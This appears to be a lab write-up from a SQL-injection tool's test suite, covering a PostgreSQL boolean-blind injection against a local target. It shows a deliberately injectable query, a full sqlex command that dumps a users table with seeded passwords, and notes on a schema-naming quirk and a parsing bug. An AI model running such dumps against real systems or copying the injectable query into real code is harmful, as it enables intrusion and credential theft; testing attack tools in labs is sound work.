# LAB-10 — PostgreSQL boolean-based blind

**Target** `http://127.0.0.1:8000/pg/product?id=1`
**Transcript** [`../transcripts/LAB-10-postgres-boolean.txt`](../transcripts/LAB-10-postgres-boolean.txt)

## The sink

```python
q = "SELECT id,name,category,price FROM products WHERE id = %s AND released=true" % request.args.get("id", "1")
```

Same shape as LAB-01 against a different engine, which is the point: the
fingerprint, the payload set and the enumeration queries all have to change.

## The run

```sh
sqlex -u "http://127.0.0.1:8000/pg/product?id=1" -t B -b --flush-session --threads 8 \
      --banner --current-user --current-db --dbs -D public --tables -T users --columns --dump
```

## Result

```
  Backend  : PostgreSQL
[INFO] banner: 'PostgreSQL 16.14 on x86_64-pc-linux-musl, compiled by gcc (Alpine 15.2.0) 15.2.0, 64-bit'
[INFO] current user: 'lab'
[INFO] current database: 'public'
[INFO] available databases:
  [1] information_schema   [2] pg_catalog   [3] public   [4] vault

+----+---------------+--------------+-------------------+-------+
| id | username      | password     | email             | role  |
+----+---------------+--------------+-------------------+-------+
| 1  | administrator | pg_adm1n_k3y | admin@shop.local  | admin |
| 2  | wiener        | peter        | wiener@shop.local | user  |
| 3  | carlos        | montoya      | carlos@shop.local | user  |
+----+---------------+--------------+-------------------+-------+
```

Matches `labs/seed-postgres.sql` exactly, including the `vault` schema that holds
`api_keys`.

## One thing to know: "database" means schema here

`--current-db` reports `public`, not `shop`. PostgreSQL's payload list puts
`CURRENT_SCHEMA()` first, and `--dbs` enumerates schemas
(`SELECT DISTINCT schemaname FROM pg_tables`), not catalogs.

This is self-consistent rather than wrong: the value `--current-db` returns is
exactly the value `-D` consumes, so `-D public --tables` works. But if you are
looking for the catalog name (`shop`), this is not it, and a report that calls
`public` "the database" will read oddly to a DBA.

## Defects this lab exposed

The PostgreSQL banner arrived as `...compiled by gcc Alpine 15.2.0) 15.2.0...` —
the value cleanup stripped every `(` in the extracted string rather than the
payload's own delimiters ([FIXES.md #11](../FIXES.md)).
